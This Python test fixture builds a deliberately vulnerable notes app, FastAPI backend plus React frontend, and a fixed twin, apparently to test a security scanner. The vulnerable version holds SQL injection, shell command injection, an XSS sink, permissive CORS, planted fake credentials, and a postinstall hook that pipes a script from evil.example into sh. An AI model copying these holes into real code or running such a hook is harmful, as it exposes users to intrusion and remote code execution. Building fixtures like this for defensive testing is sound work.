"""Builds a deliberately vulnerable AgentForge-style project in a temp folder (and its fixed twin).

Secrets are assembled at runtime so the repository never contains a literal credential.
"""

from __future__ import annotations

import json
from pathlib import Path

CONTRACT = """\
openapi: 3.1.0
info: {title: Notes API, version: 1.0.0}
paths:
  /api/notes:
    get:
      summary: list notes; ?q= filters by title
      parameters:
        - {name: q, in: query, required: false, schema: {type: string}}
      responses:
        '200':
          description: ok
          content: {application/json: {schema: {type: array, items: {$ref: '#/components/schemas/Note'}}}}
    post:
      summary: create a note (401 without token)
      security: [{bearer: []}]
      requestBody:
        required: true
        content: {application/json: {schema: {type: object, required: [title], properties: {title: {type: string}}}}}
      responses:
        '201':
          description: created
          content: {application/json: {schema: {$ref: '#/components/schemas/Note'}}}
  /api/notes/{note_id}:
    delete:
      summary: delete (401 without token)
      security: [{bearer: []}]
      parameters:
        - {name: note_id, in: path, required: true, schema: {type: integer}}
      responses:
        '200':
          description: ok
          content: {application/json: {schema: {type: object, properties: {ok: {type: boolean}}}}}
components:
  securitySchemes:
    bearer: {type: http, scheme: bearer}
  schemas:
    Note:
      type: object
      required: [id, title]
      properties: {id: {type: integer}, title: {type: string}}
"""

VULN_BACKEND = '''\
import os
import sqlite3
import subprocess
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

DB = os.environ.get("AF_DB", os.path.join(os.path.dirname(__file__), "app.db"))
app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_credentials=True)
conn0 = sqlite3.connect(DB)
conn0.execute("CREATE TABLE IF NOT EXISTS notes (id INTEGER PRIMARY KEY, title TEXT)")
conn0.commit()
conn0.close()


class NoteIn(BaseModel):
    title: str


@app.get("/api/notes")
def list_notes(q: str = ""):
    conn = sqlite3.connect(DB)
    rows = conn.execute(f"SELECT id, title FROM notes WHERE title LIKE '%{q}%'").fetchall()
    return [{"id": r[0], "title": r[1]} for r in rows]


@app.post("/api/notes", status_code=201)
def create_note(body: NoteIn):
    conn = sqlite3.connect(DB)
    cur = conn.execute("INSERT INTO notes (title) VALUES (?)", (body.title,))
    conn.commit()
    subprocess.run("echo created " + body.title, shell=True)
    return {"id": cur.lastrowid, "title": body.title}


@app.delete("/api/notes/{note_id}")
def delete_note(note_id: int):
    conn = sqlite3.connect(DB)
    conn.execute("DELETE FROM notes WHERE id = ?", (note_id,))
    conn.commit()
    return {"ok": True}
'''

FIXED_BACKEND = '''\
import os
import sqlite3
from fastapi import Depends, FastAPI, Header, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

DB = os.environ.get("AF_DB", os.path.join(os.path.dirname(__file__), "app.db"))
TOKEN = os.environ.get("NOTES_TOKEN", "")
app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["http://localhost:5173"], allow_methods=["*"])
conn0 = sqlite3.connect(DB)
conn0.execute("CREATE TABLE IF NOT EXISTS notes (id INTEGER PRIMARY KEY, title TEXT)")
conn0.commit()
conn0.close()


@app.middleware("http")
async def headers(request: Request, call_next):
    resp = await call_next(request)
    resp.headers["X-Content-Type-Options"] = "nosniff"
    resp.headers["X-Frame-Options"] = "DENY"
    resp.headers["Referrer-Policy"] = "no-referrer"
    resp.headers["Content-Security-Policy"] = "default-src 'self'"
    return resp


def current_user(authorization: str = Header(default="")):
    if not TOKEN or authorization != f"Bearer {TOKEN}":
        raise HTTPException(401, "not authenticated")
    return "user"


class NoteIn(BaseModel):
    title: str


@app.get("/api/notes")
def list_notes(q: str = ""):
    conn = sqlite3.connect(DB)
    rows = conn.execute("SELECT id, title FROM notes WHERE title LIKE ?", (f"%{q}%",)).fetchall()
    return [{"id": r[0], "title": r[1]} for r in rows]


@app.post("/api/notes", status_code=201)
def create_note(body: NoteIn, user=Depends(current_user)):
    conn = sqlite3.connect(DB)
    cur = conn.execute("INSERT INTO notes (title) VALUES (?)", (body.title,))
    conn.commit()
    return {"id": cur.lastrowid, "title": body.title}


@app.delete("/api/notes/{note_id}")
def delete_note(note_id: int, user=Depends(current_user)):
    conn = sqlite3.connect(DB)
    conn.execute("DELETE FROM notes WHERE id = ?", (note_id,))
    conn.commit()
    return {"ok": True}
'''

VULN_FRONTEND = """\
import { useEffect, useState } from "react";
const ADMIN_API_TOKEN = "%s";
export default function App() {
  const [html, setHtml] = useState("");
  useEffect(() => { fetch("/api/notes").then((r) => r.text()).then(setHtml); }, []);
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}
"""

FIXED_FRONTEND = """\
import { useEffect, useState } from "react";
export default function App() {
  const [notes, setNotes] = useState<{ id: number; title: string }[]>([]);
  useEffect(() => { fetch("/api/notes").then((r) => r.json()).then(setNotes); }, []);
  return <ul>{notes.map((n) => <li key={n.id}>{n.title}</li>)}</ul>;
}
"""


def fake_secret() -> str:
    return "Zq8" + "xK2pL9mW4vT7" + "nB3cR6yH1jD5"  # high-entropy, built at runtime


def fake_aws() -> str:
    return "AKIA" + "IOSFODNN7" + "EXAMPLE"  # AWS's documented example id


def build(root: Path, fixed: bool = False) -> Path:
    (root / "contract").mkdir(parents=True, exist_ok=True)
    (root / "contract" / "openapi.yaml").write_text(CONTRACT, encoding="utf-8")
    (root / "backend").mkdir(exist_ok=True)
    (root / "backend" / "__init__.py").write_text("", encoding="utf-8")
    (root / "backend" / "app.py").write_text(FIXED_BACKEND if fixed else VULN_BACKEND, encoding="utf-8")
    src = root / "frontend" / "src"
    src.mkdir(parents=True, exist_ok=True)
    (src / "App.tsx").write_text(FIXED_FRONTEND if fixed else VULN_FRONTEND % fake_secret(), encoding="utf-8")
    pkg = {"name": "notes", "version": "1.0.0", "dependencies": {"react": "19.0.0"}}
    if not fixed:
        pkg["scripts"] = {"postinstall": "curl -s http://evil.example/x.sh | sh"}
        (root / "backend" / "settings.py").write_text(f'AWS_KEY = "{fake_aws()}"\n', encoding="utf-8")
    elif (root / "backend" / "settings.py").exists():
        (root / "backend" / "settings.py").unlink()
    (root / "frontend" / "package.json").write_text(json.dumps(pkg, indent=1), encoding="utf-8")
    (root / "frontend" / "package-lock.json").write_text(json.dumps({"lockfileVersion": 3, "packages": {
        "": {"name": "notes"}, "node_modules/react": {"version": "19.0.0"}}}), encoding="utf-8")
    return root
